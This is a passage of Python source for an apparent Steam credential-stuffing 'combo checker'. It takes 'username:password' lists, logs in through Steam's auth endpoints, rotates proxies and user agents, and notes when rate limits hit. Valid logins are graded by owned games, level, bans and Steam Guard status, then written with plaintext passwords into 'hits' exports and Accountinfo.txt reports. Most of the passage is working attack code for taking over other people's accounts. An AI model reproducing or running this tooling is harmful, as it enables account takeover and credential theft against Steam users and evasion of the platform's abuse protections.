    if len(msg) > key_len - 11:
        raise ValueError("Password too long for RSA key size")
    pad_len = key_len - len(msg) - 3
    ps = bytearray()
    while len(ps) < pad_len:
        ps.extend(b for b in os.urandom(pad_len * 2) if b != 0)
    ps = bytes(ps[:pad_len])
    em = b"\x00\x02" + ps + b"\x00" + msg
    c = pow(int.from_bytes(em, "big"), exp, mod)
    return base64.b64encode(c.to_bytes(key_len, "big")).decode("ascii")


def normalize_proxy_url(raw: str) -> str:
    s = (raw or "").strip()
    if not s:
        return ""
    if "://" not in s:
        parts = s.split(":")
        if len(parts) == 4:
            return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
        return "http://" + s
    return s


def mask_proxy_url(proxy_url: str) -> str:
    if not proxy_url:
        return "Direct (no proxy)"
    return re.sub(r"(://[^:]+):([^@]+)@", r"\1:***@", proxy_url)


class ProxyRotator:
    def __init__(self, proxies=None):
        clean = [normalize_proxy_url(p) for p in (proxies or []) if (p or "").strip()]
        self._cycle = itertools.cycle(clean) if clean else itertools.cycle([None])
        self.count = len(clean)

    def next(self):
        with _PROXY_LOCK:
            return next(self._cycle)


def _make_auth_opener(proxy_url=None):
    jar = CookieJar()
    handlers = [
        urllib.request.HTTPCookieProcessor(jar),
        urllib.request.HTTPSHandler(context=SSL_CONTEXT),
    ]
    if proxy_url:
        handlers.append(urllib.request.ProxyHandler({"http": proxy_url, "https": proxy_url}))
    return urllib.request.build_opener(*handlers)


def _auth_headers():
    return {
        "User-Agent": _next_user_agent(),
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "Accept-Language": "en-US,en;q=0.9",
        "Origin": "https://store.steampowered.com",
        "Referer": "https://store.steampowered.com/login/",
    }


def _auth_post_form(opener, url: str, form: dict, timeout: int = 20):
    data = urllib.parse.urlencode(form).encode("utf-8")
    req = urllib.request.Request(url, data=data, headers=_auth_headers())
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with opener.open(req, timeout=timeout) as r:
            eres_hdr = int(r.headers.get("X-eresult", 0) or 0)
            body = json.loads(r.read().decode("utf-8", errors="replace") or "{}")
            return r.status, body, eres_hdr
    except urllib.error.HTTPError as e:
        eres_hdr = int((e.headers.get("X-eresult", 0) if e.headers else 0) or 0)
        try:
            body = json.loads(e.read().decode("utf-8", errors="replace") or "{}")
        except Exception:
            body = {}
        return e.code, body, eres_hdr
    except Exception as exc:
        return 0, {"_exc": str(exc)}, 0


def _auth_get_json(opener, url: str, params: dict, timeout: int = 20):
    full = url + "?" + urllib.parse.urlencode(params)
    req = urllib.request.Request(full, headers=_auth_headers())
    try:
        with opener.open(req, timeout=timeout) as r:
            eres_hdr = int(r.headers.get("X-eresult", 0) or 0)
            body = json.loads(r.read().decode("utf-8", errors="replace") or "{}")
            return r.status, body, eres_hdr
    except urllib.error.HTTPError as e:
        eres_hdr = int((e.headers.get("X-eresult", 0) if e.headers else 0) or 0)
        try:
            body = json.loads(e.read().decode("utf-8", errors="replace") or "{}")
        except Exception:
            body = {}
        return e.code, body, eres_hdr
    except Exception as exc:
        return 0, {"_exc": str(exc)}, 0


def _extract_notable_games(games_list):
    found = []
    by_id = {g["appid"]: g for g in games_list}
    for appid, name in NOTABLE_GAMES.items():
        if appid in by_id:
            found.append({"appid": appid, "name": name, "playtime": by_id[appid].get("playtime", 0)})
    found.sort(key=lambda x: x["playtime"], reverse=True)
    return found


def fetch_steam_level(steamid64, api_key="", access_token="", opener=None, timeout=TIMEOUT_SECONDS):
    params = {"steamid": steamid64}
    if access_token:
        params["access_token"] = access_token
    elif (api_key or "").strip():
        params["key"] = api_key.strip()
    else:
        return -1
    try:
        if opener is not None:
            s, r, _ = _auth_get_json(opener, STEAM_LEVEL_URL, params, timeout=timeout)
            if s == 200:
                return int((r.get("response") or {}).get("player_level", -1))
        else:
            qs = urllib.parse.urlencode(params)
            s, body = _http_request(f"{STEAM_LEVEL_URL}?{qs}", retries=2)
            if s == 200:
                return int((json.loads(body).get("response") or {}).get("player_level", -1))
    except Exception:
        pass
    return -1


def _extract_country_from_location(loc_text):
    s = (loc_text or "").strip()
    if not s:
        return ""
    parts = [p.strip() for p in s.split(",") if p.strip()]
    return parts[-1] if parts else s


def fetch_profile_xml_and_html_meta(steamid64, opener=None, timeout=TIMEOUT_SECONDS):
    """Keyless fallback that extracts VAC bans, Game bans, Trade ban, Limited status, Country,
    Visibility, Persona Name, and Avatar from Steam Community XML & HTML profile pages."""
    meta = {
        "persona_name": "",
        "avatar": "",
        "visibility": "",
        "country": "",
        "vac_bans": -1,
        "game_bans": -1,
        "trade_ban": "",
        "limited": "",
    }
    if not steamid64:
        return meta

    def _fetch_text(url):
        if opener is not None:
            try:
                req = urllib.request.Request(url, headers=_auth_headers())
                with opener.open(req, timeout=timeout) as r:
                    return r.status, r.read().decode("utf-8", errors="replace")
            except Exception:
                return 0, ""
        try:
            return _http_request(url, retries=2)
        except Exception:
            return 0, ""

    # 1) XML profile (reliable for vacBanned, tradeBanState, isLimitedAccount, location, avatar)
    xml_url = STEAM_COMMUNITY_PROFILE_XML.format(steamid=steamid64)
    st_x, body_x = _fetch_text(xml_url)
    if st_x == 200 and body_x:
        try:
            root = ET.fromstring(body_x)
            if root.find("error") is None:
                name_el = root.find("steamID")
                av_el = root.find("avatarFull")
                vis_el = root.find("privacyState")
                vac_el = root.find("vacBanned")
                trd_el = root.find("tradeBanState")
                lim_el = root.find("isLimitedAccount")
                loc_el = root.find("location")

                if name_el is not None and name_el.text:
                    meta["persona_name"] = name_el.text.strip()
                if av_el is not None and av_el.text:
                    meta["avatar"] = av_el.text.strip()
                if vis_el is not None and vis_el.text:
                    vis_map = {"public": "Public", "private": "Private", "friendsonly": "Friends Only"}
                    meta["visibility"] = vis_map.get(vis_el.text.strip().lower(), vis_el.text.strip().title())
                if vac_el is not None and vac_el.text is not None:
                    vtxt = vac_el.text.strip()
                    if vtxt.isdigit():
                        meta["vac_bans"] = int(vtxt)
                if trd_el is not None and trd_el.text:
                    tval = trd_el.text.strip()
                    meta["trade_ban"] = "No" if tval.lower() in ("none", "0", "false", "") else f"Yes ({tval})"
                if lim_el is not None and lim_el.text is not None:
                    ltxt = lim_el.text.strip()
                    if ltxt in ("0", "1"):
                        meta["limited"] = "Yes" if ltxt == "1" else "No"
                if loc_el is not None and loc_el.text:
                    c = _extract_country_from_location(loc_el.text)
                    if c:
                        meta["country"] = c
        except ET.ParseError:
            pass

    # 2) HTML profile (gets exact VAC/game ban counts & country flag if XML didn't have country)
    need_html = (meta["vac_bans"] != 0) or (meta["game_bans"] < 0) or (not meta["country"])
    if need_html:
        html_url = STEAM_COMMUNITY_PROFILE_HTML.format(steamid=steamid64)
        st_h, body_h = _fetch_text(html_url)
        if st_h == 200 and body_h and "The specified profile could not be found" not in body_h:
            m_vac = re.search(r"(\d+)\s+VAC\s+ban", body_h, re.I)
            if m_vac:
                meta["vac_bans"] = int(m_vac.group(1))
            elif meta["vac_bans"] < 0:
                meta["vac_bans"] = 0

            m_gb = re.search(r"(\d+)\s+game\s+ban", body_h, re.I)
            if m_gb:
                meta["game_bans"] = int(m_gb.group(1))
            else:
                meta["game_bans"] = 0

            if not meta["trade_ban"]:
                meta["trade_ban"] = "Yes" if "currently trade banned" in body_h.lower() else "No"

            if not meta["country"]:
                m_flag = re.search(r"countryflags/([a-z]{2})\.gif", body_h, re.I)
                if m_flag:
                    meta["country"] = m_flag.group(1).upper()

    # Default game_bans to 0 if XML succeeded cleanly
    if meta["game_bans"] < 0 and meta["vac_bans"] >= 0:
        meta["game_bans"] = 0
    if not meta["trade_ban"] and meta["vac_bans"] >= 0:
        meta["trade_ban"] = "No"
    if not meta["country"]:
        meta["country"] = "Not Set"

    return meta


def fetch_player_bans(steamid64, api_key="", access_token="", opener=None, timeout=TIMEOUT_SECONDS, xml_meta=None):
    attempts = []
    if (api_key or "").strip():
        attempts.append({"key": api_key.strip(), "steamids": steamid64})
    if access_token:
        attempts.append({"access_token": access_token, "steamids": steamid64})
    for params in attempts:
        try:
            if opener is not None:
                s, r, _ = _auth_get_json(opener, STEAM_BANS_URL, params, timeout=timeout)
                if s == 200:
                    players = (r.get("response") or {}).get("players") or []
                    if players:
                        b = players[0]
                        return {
                            "vac_bans": int(b.get("NumberOfVACBans", 0)),
                            "trade_ban": "Yes" if b.get("EconomyBan", "none") != "none" else "No",
                            "game_bans": int(b.get("NumberOfGameBans", 0)),
                        }
            else:
                qs = urllib.parse.urlencode(params)
                s, body = _http_request(f"{STEAM_BANS_URL}?{qs}", retries=2)
                if s == 200:
                    players = (json.loads(body).get("response") or {}).get("players") or []
                    if players:
                        b = players[0]
                        return {
                            "vac_bans": int(b.get("NumberOfVACBans", 0)),
                            "trade_ban": "Yes" if b.get("EconomyBan", "none") != "none" else "No",
                            "game_bans": int(b.get("NumberOfGameBans", 0)),
                        }
        except Exception:
            pass

    meta = xml_meta if isinstance(xml_meta, dict) else fetch_profile_xml_and_html_meta(steamid64, opener=opener, timeout=timeout)
    return {
        "vac_bans": meta["vac_bans"] if meta.get("vac_bans", -1) >= 0 else 0,
        "trade_ban": meta.get("trade_ban") or "No",
        "game_bans": meta["game_bans"] if meta.get("game_bans", -1) >= 0 else 0,
    }


def parse_combo_credentials(raw_input):
    s = (raw_input or "").strip()
    if not s or "://" in s or ":" not in s:
        return None
    u, p = s.split(":", 1)
    u, p = u.strip(), p.strip()
    if u and p:
        return u, p
    return None


def check_steam_credentials(username: str, password: str, proxy_url=None, api_key="", timeout: int = 20, level_threshold: int = 10, paid_threshold: int = 10):
    """Full Steam Auth credential check (from mycode.py, with X-eresult & access_token bugs fixed)."""
    opener = _make_auth_opener(proxy_url)

    # Step 1: Seed session cookie
    try:
        req = urllib.request.Request(STEAM_LOGIN_PAGE, headers=_auth_headers())
        opener.open(req, timeout=timeout).close()
    except Exception:
        pass

    # Step 2: Get RSA public key
    s, r, _ = _auth_get_json(opener, STEAM_RSA_URL, {"account_name": username}, timeout=timeout)
    rsa = r.get("response") or {}
    if s != 200 or not rsa.get("publickey_mod"):
        exc_msg = r.get("_exc")
        raise SteamAPIError(f"RSA key failed: {exc_msg or f'HTTP {s}'}")

    # Step 3: Encrypt password (pure Python RSA PKCS#1 v1.5)
    try:
        enc_pass = _rsa_encrypt(password, rsa["publickey_mod"], rsa["publickey_exp"])
    except Exception as exc:
        raise SteamAPIError(f"RSA encrypt error: {exc}")

    # Step 4: BeginAuthSessionViaCredentials (check BOTH X-eresult header & JSON response)
    s, r, eres_hdr = _auth_post_form(
        opener,
        STEAM_BEGIN_AUTH_URL,
        {
            "account_name": username,
            "encrypted_password": enc_pass,
            "encryption_timestamp": rsa["timestamp"],
            "remember_login": "true",
            "persistence": "1",
            "website_id": "Store",
        },
        timeout=timeout,
    )
    resp = r.get("response") or {}
    eresult = int(resp.get("eresult", 0) or eres_hdr or 0)

    if eresult in (ERESULT_INVALID_PW, ERESULT_ACCOUNT_404) or s == 401:
        raise SteamAPIError("BAD: Invalid password or account not found.")
    if eresult == ERESULT_RATE_LIMIT or s == 429:
        raise SteamAPIError("Rate-limited by Steam (EResult 84 / HTTP 429). Try a proxy or wait.")
    if s == 200 and not resp:
        raise SteamAPIError("BAD: Invalid credentials.")
    if not resp.get("client_id"):
        reason = resp.get("error_message") or r.get("_exc") or f"BeginAuth HTTP {s} (EResult {eresult})"
        raise SteamAPIError(reason)

    steamid = str(resp.get("steamid", ""))
    client_id = str(resp.get("client_id", ""))
    request_id = resp.get("request_id", "")

    # Detect Steam Guard
    confirmations = resp.get("allowed_confirmations") or []
    guard_types = {int(c.get("confirmation_type", 0)) for c in confirmations}
    has_guard = bool(guard_types - GUARD_NONE_TYPES)
    if GUARD_DEVICE in guard_types or GUARD_DEVICE_CONF in guard_types:
        guard_label = "Mobile"
    elif GUARD_EMAIL in guard_types:
        guard_label = "Email"
    else:
        guard_label = "None"

    if has_guard:
        # Guard hit: credentials valid, 2FA active — enrich with public XML/HTML metadata
        gmeta = fetch_profile_xml_and_html_meta(steamid, opener=opener, timeout=timeout) if steamid else {}
        g_country = gmeta.get("country") or "Not Set"
        g_vac = gmeta["vac_bans"] if gmeta.get("vac_bans", -1) >= 0 else 0
        g_gbans = gmeta["game_bans"] if gmeta.get("game_bans", -1) >= 0 else 0
        g_trade = gmeta.get("trade_ban") or "No"
        g_lim = gmeta.get("limited") or "N/A"
        g_vis = gmeta.get("visibility") or f"Guard ({guard_label})"
        return {
            "working": True,
            "auth_mode": True,
            "username": username,
            "password": password,
            "steamid64": steamid,
            "persona_name": gmeta.get("persona_name") or username,
            "profile_url": f"https://steamcommunity.com/profiles/{steamid}/" if steamid else "",
            "avatar": gmeta.get("avatar") or "",
            "visibility": g_vis,
            "guard": guard_label,
            "country": g_country,
            "level": -1,
            "vac_bans": g_vac,
            "trade_ban": g_trade,
            "game_bans": g_gbans,
            "limited": g_lim,
            "has_value": False,
            "games_public": False,
            "games_count": 0,
            "games_list": [],
            "games_names": [],
            "notable_games": [],
            "stats": classify_games_library([], live_lookup=False),
            "classification": compute_account_classification(-1, 0, level_threshold, paid_threshold),
            "community_status": "Good Standing",
            "games_note": f"Steam Guard ({guard_label}) active — valid credentials, 2FA locked",
            "plan": (
                f"Guard = {guard_label} | Country = {g_country} | Level = N/A | "
                f"Games = N/A | VACBans = {g_vac} | Tradeban = {g_trade} | Limited = {g_lim}"
            ),
            "checked_at": time.strftime("%d %b %Y • %I:%M %p"),
        }

    # Step 5: Poll for access_token
    access_token = None
    for attempt in range(AUTH_MAX_POLL):
        ps, pr_raw, _ = _auth_post_form(
            opener,
            STEAM_POLL_AUTH_URL,
            {"client_id": client_id, "request_id": request_id},
            timeout=timeout,
        )
        pr = pr_raw.get("response") or {}
        if pr.get("access_token"):
            access_token = pr["access_token"]
            break
        if attempt < AUTH_MAX_POLL - 1:
            time.sleep(AUTH_POLL_DELAY)

    if not access_token:
        raise SteamAPIError("Poll failed: no access_token returned.")

    # Step 6: Owned Games (authenticated)
    gs, gr, _ = _auth_get_json(
        opener,
        STEAM_OWNED_GAMES_URL,
        {
            "access_token": access_token,
            "steamid": steamid,
            "include_appinfo": "true",
            "include_played_free_games": "false",
        },
        timeout=timeout,
    )
    games_list = []
    game_count = 0
    if gs == 200:
        gresp = gr.get("response") or {}
        game_count = int(gresp.get("game_count", 0) or 0)
        for g in gresp.get("games") or []:
            games_list.append({
                "appid": int(g.get("appid", 0) or 0),
                "name": str(g.get("name", f"AppID {g.get('appid', '?')}")),
                "playtime": int(g.get("playtime_forever", 0) or 0),
            })
        games_list.sort(key=lambda x: x["playtime"], reverse=True)
        if game_count == 0 and games_list:
            game_count = len(games_list)

    # Step 7: Steam Level
    level = fetch_steam_level(steamid, api_key=api_key, access_token=access_token, opener=opener, timeout=timeout)

    # Step 8: Player Summary (API key / access_token + XML/HTML metadata fallback)
    summary = {}
    for sparams in (
        ([{"key": api_key.strip(), "steamids": steamid}] if (api_key or "").strip() else [])
        + [{"access_token": access_token, "steamids": steamid}]
    ):
        ss, sr, _ = _auth_get_json(opener, STEAM_PLAYER_SUMMARIES_URL, sparams, timeout=timeout)
        if ss == 200:
            players = (sr.get("response") or {}).get("players") or []
            if players:
                summary = players[0]
                break

    xml_meta = fetch_profile_xml_and_html_meta(steamid, opener=opener, timeout=timeout) if steamid else {}

    avatar_url = summary.get("avatarfull") or summary.get("avatarmedium") or xml_meta.get("avatar") or ""
    persona = summary.get("personaname") or xml_meta.get("persona_name") or username
    country = (summary.get("loccountrycode") or "").upper() or xml_meta.get("country") or "Not Set"
    vis = (
        _visibility_label(summary.get("communityvisibilitystate"))
        if summary
        else (xml_meta.get("visibility") or "Public")
    )

    # Step 9: Player Bans (API + XML/HTML fallback — never stuck on N/A)
    bans = fetch_player_bans(steamid, api_key=api_key, access_token=access_token, opener=opener, timeout=timeout, xml_meta=xml_meta)
    vac_bans = bans["vac_bans"]
    trade_ban = bans["trade_ban"]
    limited = xml_meta.get("limited") or ("Yes" if (level == 0 and game_count == 0) else "No")
    has_value = game_count > 0

    notable = _extract_notable_games(games_list)
    names_formatted = [
        f"{'⭐ ' if g['appid'] in NOTABLE_GAMES else ''}{g['name']}"
        + (f" ({format_playtime(g['playtime'])})" if g["playtime"] > 0 else "")
        for g in games_list
    ]

    lvl_str = str(level) if level >= 0 else "N/A"
    vac_str = str(vac_bans) if vac_bans >= 0 else "N/A"
    plan = (
        f"Guard = {guard_label} | Country = {country} | Level = {lvl_str} | "
        f"Games = {game_count} | VACBans = {vac_str} | Tradeban = {trade_ban} | Limited = {limited}"
    )

    stats = classify_games_library(games_list, opener=opener, timeout=timeout, live_lookup=True)
    classification = compute_account_classification(level, stats["paid_count"], level_threshold=level_threshold, paid_threshold=paid_threshold)
    comm_status = "Restricted" if (bans.get("trade_ban", "").startswith("Yes") or bans.get("vac_bans", 0) > 0) else "Good Standing"

    return {
        "working": True,
        "auth_mode": True,
        "username": username,
        "password": password,
        "steamid64": steamid,
        "persona_name": persona,
        "profile_url": summary.get("profileurl") or f"https://steamcommunity.com/profiles/{steamid}/",
        "avatar": avatar_url,
        "visibility": vis,
        "guard": guard_label,
        "country": country,
        "level": level,
        "vac_bans": vac_bans,
        "trade_ban": trade_ban,
        "game_bans": bans["game_bans"],
        "limited": limited,
        "has_value": has_value,
        "games_public": True,
        "games_count": game_count,
        "games_list": games_list,
        "games_names": names_formatted,
        "notable_games": notable,
        "stats": stats,
        "classification": classification,
        "community_status": comm_status,
        "games_note": f"{game_count} owned games (Auth Session)",
        "plan": plan,
        "checked_at": time.strftime("%d %b %Y • %I:%M %p"),
    }


def _hits_section_header(title: str, width: int = 50) -> str:
    inner = f" {title} "
    dashes = max(2, width - len(inner))
    left = dashes // 2
    right = dashes - left
    return "-" * left + inner + "-" * right


def build_hits_txt_export(results_list) -> str:
    value_hits = [r for r in results_list if r.get("ok") and r.get("has_value")]
    no_value_hits = [r for r in results_list if r.get("ok") and not r.get("has_value")]
    if not value_hits and not no_value_hits:
        return ""
    out = []
    out.append(_hits_section_header("No Value"))
    if no_value_hits:
        for i, r in enumerate(no_value_hits, 1):
            cred = f"{r['username']}:{r['password']}" if r.get("username") and r.get("password") else f"{r['name']} ({r['sid']})"
            out.append(f"{i}. {cred} | {r.get('plan', 'N/A')}")
    else:
        out.append("(none)")
    out.append("")
    out.append(_hits_section_header("Has Value"))
    if value_hits:
        for i, r in enumerate(value_hits, 1):
            cred = f"{r['username']}:{r['password']}" if r.get("username") and r.get("password") else f"{r['name']} ({r['sid']})"
            out.append(f"{i}. {cred} | {r.get('plan', 'N/A')}")
            glist = r.get("games_list") or []
            if glist:
                out.append(f"   Games ({len(glist)} total):")
                for j, g in enumerate(glist, 1):
                    pt = format_playtime(g.get("playtime", 0))
                    star = " ⭐" if g.get("appid") in NOTABLE_GAMES else ""
                    out.append(f"     {j:3}. {g.get('name', '?')}{star}  [{pt}]")
                out.append("")
            elif r.get("names"):
                out.append(f"   Games ({len(r['names'])} total):")
                for j, gname in enumerate(r["names"], 1):
                    out.append(f"     {j:3}. {gname}")
                out.append("")
    else:
        out.append("(none)")
    return "\n".join(out) + "\n"


def check_steam_account(raw_input, api_key="", use_cache=True, proxy_url=None, timeout=TIMEOUT_SECONDS, level_threshold=10, paid_threshold=10):
    # If username:password combo is provided, use the full Steam Auth flow
    combo = parse_combo_credentials(raw_input)
    if combo:
        user, pw = combo
        return check_steam_credentials(user, pw, proxy_url=proxy_url, api_key=api_key, timeout=timeout, level_threshold=level_threshold, paid_threshold=paid_threshold)

    kind, val = parse_steam_input(raw_input)
    if kind == "invalid":
        raise SteamAPIError("Invalid format. Use username:password, SteamID64, Profile URL, or Vanity.")

    cache_key = f"{kind}:{val.lower()}:{bool(api_key.strip())}"
    cached = _STEAM_CACHE.get(cache_key)
    if use_cache and cached and (time.time() - cached["ts"]) < CACHE_TTL_SECONDS:
        return cached["data"]

    steamid64 = val if kind == "steamid64" else resolve_vanity(val, api_key=api_key)
    prof = fetch_profile(steamid64, api_key=api_key)
    games = fetch_owned_games(steamid64, api_key=api_key)
    xml_meta = fetch_profile_xml_and_html_meta(steamid64)
    level = fetch_steam_level(steamid64, api_key=api_key)
    bans = fetch_player_bans(steamid64, api_key=api_key, xml_meta=xml_meta)

    pub_country = prof.get("country", "")
    if not pub_country or pub_country == "N/A":
        pub_country = xml_meta.get("country") or "Not Set"
    prof["country"] = pub_country
    pub_limited = xml_meta.get("limited") or "No"

    g_cnt = games["count"]
    lvl_str = str(level) if level >= 0 else "N/A"
    vac_str = str(bans["vac_bans"]) if bans["vac_bans"] >= 0 else "0"
    plan = (
        f"Public Lookup | Country = {pub_country} | Level = {lvl_str} | "
        f"Games = {g_cnt} | VACBans = {vac_str} | Tradeban = {bans['trade_ban']} | Limited = {pub_limited}"
    )

    pub_glist = games.get("games_list", [])
    pub_stats = classify_games_library(pub_glist, live_lookup=bool(pub_glist))
    pub_cls = compute_account_classification(level, pub_stats["paid_count"], level_threshold=level_threshold, paid_threshold=paid_threshold)
    pub_comm = "Restricted" if (bans.get("trade_ban", "").startswith("Yes") or bans.get("vac_bans", 0) > 0) else "Good Standing"

    res = {
        "working": True,
        "auth_mode": False,
        "username": "",
        "password": "",
        "steamid64": prof["steamid64"],
        "persona_name": prof["persona_name"],
        "profile_url": prof["profile_url"],
        "avatar": prof["avatar"],
        "visibility": prof["visibility"],
        "guard": "N/A",
        "country": prof.get("country", "N/A"),
        "level": level,
        "vac_bans": bans["vac_bans"],
        "trade_ban": bans["trade_ban"],
        "game_bans": bans["game_bans"],
        "limited": pub_limited,
        "has_value": g_cnt > 0,
        "games_public": games["public"],
        "games_count": g_cnt,
        "games_list": games.get("games_list", []),
        "games_names": games["names"],
        "notable_games": games.get("notable", []),
        "stats": pub_stats,
        "classification": pub_cls,
        "community_status": pub_comm,
        "games_note": games["note"],
        "plan": plan,
        "checked_at": time.strftime("%d %b %Y • %I:%M %p"),
    }
    _STEAM_CACHE[cache_key] = {"ts": time.time(), "data": res}
    return res



# ===================== ACCOUNT STATISTICS, PAID/FREE CLASSIFIER & ACCOUNTINFO.TXT =====================
_APP_PRICE_CACHE = {}  # appid -> {"status": "paid"|"free"|"unknown", "ts": float}
_APP_PRICE_TTL = 86400.0


def _store_fetch_json(url, opener=None, timeout=12):
    try:
        if opener is not None:
            req = urllib.request.Request(url, headers=_auth_headers())
            with opener.open(req, timeout=timeout) as r:
                if r.status == 200:
                    return json.loads(r.read().decode("utf-8", errors="replace") or "{}")
            return {}
        st, body = _http_request(url, retries=2)
        if st == 200 and body:
            return json.loads(body)
    except Exception:
        pass
    return {}


def classify_games_library(games_list, opener=None, timeout=12, live_lookup=True, max_basic_checks=15):
    """Classify games into Verified Paid, Verified Free-to-Play, and Unknown using Steam Store API.

    Never assumes paid or free when pricing cannot be verified — unverified titles are placed
    in `unknown_games`.
    """
    paid_games = []
    free_games = []
    unknown_games = []
    now = time.time()

    to_batch = []
    for g in games_list or []:
        aid = int(g.get("appid", 0) or 0)
        if aid <= 0:
            continue
        cached = _APP_PRICE_CACHE.get(aid)
        if not cached or (now - cached["ts"]) > _APP_PRICE_TTL:
            if aid not in to_batch:
                to_batch.append(aid)

    if live_lookup and to_batch:
        still_need_basic = []
        for i in range(0, len(to_batch), 40):
            chunk = to_batch[i:i + 40]
            qs = urllib.parse.urlencode({"appids": ",".join(str(x) for x in chunk), "cc": "us", "filters": "price_overview"})
            data = _store_fetch_json(f"{STEAM_STORE_APPDETAILS_URL}?{qs}", opener=opener, timeout=timeout)
            for aid in chunk:
                entry = data.get(str(aid)) if isinstance(data, dict) else None
                if isinstance(entry, dict) and entry.get("success"):
                    d = entry.get("data")
                    po = d.get("price_overview") if isinstance(d, dict) else None
                    if isinstance(po, dict) and (int(po.get("initial", 0) or 0) > 0 or int(po.get("final", 0) or 0) > 0):
                        _APP_PRICE_CACHE[aid] = {"status": "paid", "ts": now}
                        continue
                still_need_basic.append(aid)

        for aid in still_need_basic[:max_basic_checks]:
            qs = urllib.parse.urlencode({"appids": str(aid), "cc": "us", "filters": "basic"})
            data = _store_fetch_json(f"{STEAM_STORE_APPDETAILS_URL}?{qs}", opener=opener, timeout=timeout)
            entry = data.get(str(aid)) if isinstance(data, dict) else None
            if isinstance(entry, dict) and entry.get("success") and isinstance(entry.get("data"), dict):
                is_free = entry["data"].get("is_free")
                if is_free is True:
                    _APP_PRICE_CACHE[aid] = {"status": "free", "ts": now}
                elif is_free is False:
                    _APP_PRICE_CACHE[aid] = {"status": "paid", "ts": now}
                else:
                    _APP_PRICE_CACHE[aid] = {"status": "unknown", "ts": now}
            else:
                _APP_PRICE_CACHE[aid] = {"status": "unknown", "ts": now}

    for g in games_list or []:
        aid = int(g.get("appid", 0) or 0)
        entry = {
            "appid": aid,
            "name": str(g.get("name", f"App {aid or '?'}")),
            "playtime": int(g.get("playtime", 0) or 0),
        }
        st = _APP_PRICE_CACHE.get(aid, {}).get("status", "unknown") if aid > 0 else "unknown"
        if st == "paid":
            paid_games.append(entry)
        elif st == "free":
            free_games.append(entry)
        else:
            unknown_games.append(entry)

    paid_pt = sum(x["playtime"] for x in paid_games)
    free_pt = sum(x["playtime"] for x in free_games)
    unknown_pt = sum(x["playtime"] for x in unknown_games)
    total_pt = paid_pt + free_pt + unknown_pt
    played_cnt = sum(1 for x in (games_list or []) if int(x.get("playtime", 0) or 0) > 0)

    return {
        "paid_games": paid_games,
        "free_games": free_games,
        "unknown_games": unknown_games,
        "paid_count": len(paid_games),
        "free_count": len(free_games),
        "unknown_count": len(unknown_games),
        "paid_playtime": paid_pt,
        "free_playtime": free_pt,
        "unknown_playtime": unknown_pt,
        "total_playtime": total_pt,
        "played_games_count": played_cnt,
    }


def compute_account_classification(level, paid_count, level_threshold=10, paid_threshold=10):
    """Informational account milestone labels based on transparent, configurable criteria.
    Not a monetary or resale valuation."""
    lvl = int(level) if isinstance(level, int) and level >= 0 else 0
    paid = int(paid_count or 0)
    lt = max(1, int(level_threshold or 10))
    pt = max(1, int(paid_threshold or 10))

    criteria = []
    has_lvl = lvl >= lt
    has_lib = paid >= pt
    if has_lvl:
        criteria.append(f"Steam Level {lvl} >= {lt}")
    if has_lib:
        criteria.append(f"{paid} verified paid titles >= {pt}")

    if has_lvl and has_lib:
        label = "Level + Library Milestone"
    elif has_lvl:
        label = "Level Milestone"
    elif has_lib:
        label = "Library Milestone"
    else:
        label = "Basic"
        criteria.append(f"Below configured thresholds (Level < {lt}, Verified Paid < {pt})")

    return {
        "label": label,
        "criteria": criteria,
        "criteria_text": "; ".join(criteria),
    }


def build_accountinfo_txt(account):
    """Generate clean UTF-8 Accountinfo.txt report including Account Credentials when available."""
    acc = account if isinstance(account, dict) else {}
    pname = acc.get("persona_name") or "Unknown"
    uname = (acc.get("username") or "").strip()
    upass = (acc.get("password") or "").strip()
    creds_line = f"{uname}:{upass}" if (uname and upass) else (uname if uname else "N/A (Public Lookup)")
    sid = acc.get("steamid64") or "Unknown"
    uuid_val = (acc.get("uuid") or "").strip()
    prof_url = acc.get("profile_url") or (f"https://steamcommunity.com/profiles/{sid}/" if sid != "Unknown" else "Unavailable")
    vis = acc.get("visibility") or "Unknown"
    country = acc.get("country") or "Not Set"
    lvl_raw = acc.get("level", -1)
    level = str(lvl_raw) if isinstance(lvl_raw, int) and lvl_raw >= 0 else "Unavailable"

    stats = acc.get("stats") if isinstance(acc.get("stats"), dict) else {}
    total_games = acc.get("games_count", 0)
    paid_games = stats.get("paid_games") or []
    free_games = stats.get("free_games") or []
    unknown_games = stats.get("unknown_games") or []
    paid_cnt = stats.get("paid_count", len(paid_games))
    free_cnt = stats.get("free_count", len(free_games))
    unk_cnt = stats.get("unknown_count", len(unknown_games))
    total_pt = format_playtime(stats.get("total_playtime", 0))
    played_cnt = stats.get("played_games_count", 0)

    cls = acc.get("classification") if isinstance(acc.get("classification"), dict) else {}
    cls_label = cls.get("label", "Basic")
    cls_criteria = cls.get("criteria_text", "")

    vac_raw = acc.get("vac_bans", 0)
    vac_bans = str(vac_raw) if isinstance(vac_raw, int) and vac_raw >= 0 else "0"
    gb_raw = acc.get("game_bans", 0)
    game_bans = str(gb_raw) if isinstance(gb_raw, int) and gb_raw >= 0 else "0"
    trade_ban = acc.get("trade_ban") or "No"
    comm_status = acc.get("community_status") or "Good Standing"
    limited = acc.get("limited") or "No"

    def _fmt_list(items):
        if not items:
            return "  (none)"
        return "\n".join(
            f"  {i:3}. {g['name']} — {format_playtime(g.get('playtime', 0))}"
            for i, g in enumerate(items, 1)
        )

    notable = acc.get("notable_games") or []
    notable_txt = (
        "\n".join(f"  - {n['name']} ({format_playtime(n.get('playtime', 0))})" for n in notable)
        if notable
        else "  (none detected)"
    )

    lines = [
        "STEAM ACCOUNT INFORMATION",
        "=========================",
        "",
        f"Account Credentials: {creds_line}",
        f"Persona Name: {pname}",
        f"SteamID64: {sid}",
    ]
    if uuid_val:
        lines.append(f"UUID: {uuid_val}")
    lines.extend([
        f"Profile URL: {prof_url}",
        f"Visibility: {vis}",
        f"Country: {country}",
        f"Steam Level: {level}",
        "",
        "ACCOUNT STATISTICS",
        "==================",
        "",
        f"Total Games: {total_games}",
        f"Paid Games: {paid_cnt} (Total Playtime: {format_playtime(stats.get('paid_playtime', 0))})",
        f"Free Games: {free_cnt} (Total Playtime: {format_playtime(stats.get('free_playtime', 0))})",
        f"Unknown Games: {unk_cnt}",
        f"Total Playtime: {total_pt}",
        f"Games With Recorded Playtime: {played_cnt}",
        f"Account Classification: {cls_label} ({cls_criteria})",
        "Note: Classification labels are informational stats only, not monetary or resale valuations.",
        "",
        "BAN INFORMATION",
        "===============",
        "",
        f"VAC Bans: {vac_bans}",
        f"Game Bans: {game_bans}",
